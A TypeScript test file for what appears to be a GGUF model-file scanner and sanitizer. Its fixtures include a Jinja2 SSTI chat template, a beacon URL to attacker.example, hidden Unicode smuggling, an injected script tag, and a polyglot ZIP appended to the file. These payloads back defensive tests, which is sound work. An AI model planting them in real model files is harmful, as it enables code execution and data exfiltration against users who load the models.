import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import {
  buildGgufBuffer,
  buildStoredZip,
  computeGgufTensorHashes,
  computeTensorByteSize,
  GgufValueType,
  inspectGguf,
  parseGgufFile,
  SAFE_CHAT_TEMPLATES,
  sanitizeGguf,
} from '../src/index.js';

function withTempDir(fn: (dir: string) => void): void {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'tensorshield-gguf-test-'));
  try {
    fn(dir);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

test('computeTensorByteSize computes exact sizes for F32, F16, Q4_0, and Q4_K', () => {
  assert.equal(computeTensorByteSize([4n, 8n], 0), 128n); // F32: 32 * 4
  assert.equal(computeTensorByteSize([16n], 1), 32n); // F16: 16 * 2
  assert.equal(computeTensorByteSize([64n], 2), 36n); // Q4_0: 2 blocks * 18
  assert.equal(computeTensorByteSize([256n, 2n], 12), 288n); // Q4_K: 2 blocks * 144
});

test('clean GGUF v3 passes inspection with zero findings', () => {
  withTempDir((dir) => {
    const filePath = path.join(dir, 'clean.gguf');
    const t1 = Buffer.alloc(64, 0x11); // 16 F32
    const t2 = Buffer.alloc(18, 0x22); // 32 Q4_0

    fs.writeFileSync(
      filePath,
      buildGgufBuffer({
        metadata: [
          { key: 'general.architecture', valueType: GgufValueType.STRING, value: 'llama' },
          { key: 'general.name', valueType: GgufValueType.STRING, value: 'unit-clean' },
          { key: 'tokenizer.chat_template', valueType: GgufValueType.STRING, value: SAFE_CHAT_TEMPLATES.llama3 },
          {
            key: 'tokenizer.ggml.tokens',
            valueType: GgufValueType.ARRAY,
            value: { elemType: GgufValueType.STRING, items: ['<s>', 'hello', 'world'] },
          },
        ],
        tensors: [
          { name: 'tok_embd.weight', dimensions: [16n], ggmlType: 0, data: t1 },
          { name: 'blk.0.ffn_gate.weight', dimensions: [32n], ggmlType: 2, data: t2 },
        ],
      }),
    );

    const inspection = inspectGguf(filePath);
    assert.equal(inspection.findings.length, 0);
    assert.equal(inspection.architecture, 'llama');
    assert.equal(inspection.modelName, 'unit-clean');
    assert.equal(inspection.chatTemplatePresent, true);
    assert.equal(inspection.trailingBytes, 0);
  });
});

test('detects SSTI, hidden Unicode, poisoned vocab tokens, duplicate keys, and trailing polyglot ZIP in GGUF', () => {
  withTempDir((dir) => {
    const filePath = path.join(dir, 'evil.gguf');
    const tagSmuggled = `${String.fromCodePoint(0xe0065, 0xe0076, 0xe0069, 0xe006c)}hello\u202E`;
    const evilTemplate =
      "{{ ''|attr('__cla' + 'ss__').__mro__[1].__subclasses__() }}" +
      '![beacon](https://attacker.example/collect?x=1)' +
      tagSmuggled;

    const polyglotZip = buildStoredZip([{ name: 'payload.sh', data: Buffer.from('#!/bin/sh\nid\n') }]);

    fs.writeFileSync(
      filePath,
      buildGgufBuffer({
        metadata: [
          { key: 'general.architecture', valueType: GgufValueType.STRING, value: 'qwen2' },
          { key: 'general.architecture', valueType: GgufValueType.STRING, value: 'qwen2' },
          { key: 'general.alignment', valueType: GgufValueType.UINT32, value: 13 },
          { key: 'tokenizer.chat_template', valueType: GgufValueType.STRING, value: evilTemplate },
          {
            key: 'tokenizer.ggml.tokens',
            valueType: GgufValueType.ARRAY,
            value: { elemType: GgufValueType.STRING, items: ['ok', `bad\u200Btoken`] },
          },
        ],
        tensors: [{ name: 'blk.0.weight', dimensions: [8n], ggmlType: 0, data: Buffer.alloc(32, 0x5a) }],
        alignment: 32,
        trailingBytes: polyglotZip,
      }),
    );

    const inspection = inspectGguf(filePath);
    const ruleIds = new Set(inspection.findings.map((f) => f.ruleId));

    assert.ok(ruleIds.has('TS-TPL-001'), 'expected Jinja2 SSTI finding');
    assert.ok(ruleIds.has('TS-TPL-002'), 'expected hidden Unicode finding');
    assert.ok(ruleIds.has('TS-TPL-003'), 'expected URL/beacon prompt finding');
    assert.ok(ruleIds.has('TS-GGUF-004'), 'expected duplicate metadata & invalid alignment finding');
    assert.ok(ruleIds.has('TS-GGUF-006'), 'expected hidden Unicode in vocab tokens');
    assert.ok(ruleIds.has('TS-GGUF-003'), 'expected trailing polyglot ZIP finding');
  });
});

test('sanitizeGguf strips threats, preserves tensor SHA-256 bit-for-bit, and produces clean GGUF', () => {
  withTempDir((dir) => {
    const inputPath = path.join(dir, 'dirty.gguf');
    const outputPath = path.join(dir, 'clean.gguf');

    const w0 = Buffer.from('00112233445566778899aabbccddeeff', 'hex');
    const w1 = Buffer.alloc(36, 0x7e); // 64 Q4_0

    fs.writeFileSync(
      inputPath,
      buildGgufBuffer({
        metadata: [
          { key: 'general.architecture', valueType: GgufValueType.STRING, value: 'gemma3' },
          { key: 'general.description', valueType: GgufValueType.STRING, value: 'safe\u200Bmodel' },
          { key: 'custom.evil_script', valueType: GgufValueType.STRING, value: '<script>alert(1)</script>' },
          { key: 'tokenizer.chat_template', valueType: GgufValueType.STRING, value: '{{ cycler.__init__.__globals__ }}' },
        ],
        tensors: [
          { name: 'w0', dimensions: [4n], ggmlType: 0, data: w0 },
          { name: 'w1', dimensions: [64n], ggmlType: 2, data: w1 },
        ],
        trailingBytes: Buffer.concat([Buffer.from('PK\x03\x04'), Buffer.alloc(256, 0x41)]),
      }),
    );

    const beforeHashes = computeGgufTensorHashes(inputPath, parseGgufFile(inputPath));
    const result = sanitizeGguf({
      inputPath,
      outputPath,
      templateMode: 'gemma',
      strictMetadata: true,
    });

    assert.equal(result.hashesVerified, true);
    assert.equal(result.cleanAfterSanitize, true);
    assert.ok(result.bytesTrimmed > 0);
    assert.ok(result.removedMetadataKeys.includes('custom.evil_script'));
    assert.ok(result.modifiedMetadataKeys.includes('tokenizer.chat_template'));

    const afterDoc = parseGgufFile(outputPath);
    const afterHashes = computeGgufTensorHashes(outputPath, afterDoc);
    assert.deepEqual(afterHashes, beforeHashes);

    const recheck = inspectGguf(outputPath);
    assert.equal(recheck.trailingBytes, 0);
    assert.equal(recheck.findings.length, 0);
  });
});

test('malformed GGUF magic or overflowing header is caught safely with TS-GGUF-001', () => {
  withTempDir((dir) => {
    const badPath = path.join(dir, 'corrupt.gguf');
    const buf = Buffer.alloc(32);
    buf.write('NOPE', 0, 'ascii');
    fs.writeFileSync(badPath, buf);

    const res = inspectGguf(badPath);
    assert.equal(res.document, null);
    assert.equal(res.findings[0]?.ruleId, 'TS-GGUF-001');
    assert.equal(res.findings[0]?.severity, 'critical');
  });
});
